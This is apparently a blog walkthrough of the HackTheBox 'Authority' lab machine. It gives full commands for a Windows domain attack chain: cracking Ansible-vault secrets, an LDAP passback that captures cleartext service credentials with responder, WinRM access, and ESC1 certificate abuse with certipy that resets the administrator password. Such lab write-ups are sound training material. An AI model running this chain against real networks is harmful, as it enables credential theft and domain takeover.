---
title: "Hackthebox Authority Walkthrough"
description: "Hackthebox Authority Walkthrough"
date: 2026-11-07 20:07:09 +0530
categories: [Walkthrough]
tags: [hackthebox,Authority,Walkthrough,Windows]
image :
    path : /assets/img/authority/banner.png
---

- Authority is a Windows Medium Level Machine . an open SMB share leaks an Ansible role for PWM with vault-encrypted secrets , i crack the vault to reach the PWM admin , point its LDAP config at myself to capture the `svc_ldap` cleartext password , and abuse an ESC1 certificate template to mint an administrator certificate and take over the domain .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows a full domain controller for `authority.htb` plus a Tomcat / PWM app on 8443 .

```
$ nmap -sC -sV -p- 10.129.251.123 --min-rate=5000 -oN authority.nmap

53,88,135,139,389,445,464,636,3268  Active Directory / LDAP
8443/tcp open  ssl/http  Apache Tomcat ( /pwm )
```

- guest can read the `Development` share , which holds an Ansible automation tree for PWM .

```
$ smbmap -H authority.htb -u guest -p ''
    Development   READ ONLY
```

![](/assets/img/authority/20260210155346.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the PWM role's `defaults/main.yml` holds three Ansible-vault secrets . i convert them with ansible2john and crack all three to the same vault password with hashcat mode 16900 .

```
$ ansible2john vault1 ; ansible2john vault2 ; ansible2john vault3
$ hashcat -m 16900 multi_hash /usr/share/wordlists/rockyou.txt
...:!@#$%^&*
```

- decrypting the vaults gives the PWM admin creds .

```
pwm_admin_login    : svc_pwm
pwm_admin_password : pWm_@dm!N_!23
```

- PWM is in configuration mode , so i log into the config editor and change the LDAP server URL to point at my own box , then hit the test button . PWM connects to me in cleartext and hands over the service account password .

```
$ sudo responder -I tun0
[LDAP] Cleartext Username : CN=svc_ldap,...
[LDAP] Cleartext Password : lDaP_1n_th3_cle4r!
```

- those creds work over WinRM for a shell as svc_ldap and user.txt .

```
$ evil-winrm -i 10.129.229.56 -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- certipy flags the `CorpVPN` template as ESC1 — it allows client authentication and lets the enrollee supply the subject , and Domain Computers can enroll .

```
$ certipy-ad find -u svc_ldap -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.229.56 -vulnerable
    ESC1 : Enrollee supplies subject and template allows client authentication.
```

- svc_ldap can add a machine account , so i create one and request a cert from CorpVPN with a UPN of administrator .

```
$ addcomputer.py 'authority.htb/svc_ldap:lDaP_1n_th3_cle4r!' -computer-name 'HACKER-PC$' -computer-pass 'ComputerPassword123!'
$ certipy-ad req -u 'HACKER-PC$' -p 'ComputerPassword123!' -template CorpVPN -ca AUTHORITY-CA -upn administrator@authority.htb
```

- PKINIT is disabled on this DC , so instead of a TGT i use the cert with the LDAP shell to reset the administrator password , then log in and read root.txt .

```
$ certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.229.56 -ldap-shell
# change_password administrator 'P@ssw0rd123!'
$ evil-winrm -i 10.129.229.56 -u Administrator -p 'P@ssw0rd123!'
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

- Authority done . an open SMB share leaking Ansible-vault PWM secrets , an LDAP config passback to capture svc_ldap , and an ESC1 template abused to mint an administrator certificate for domain takeover .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
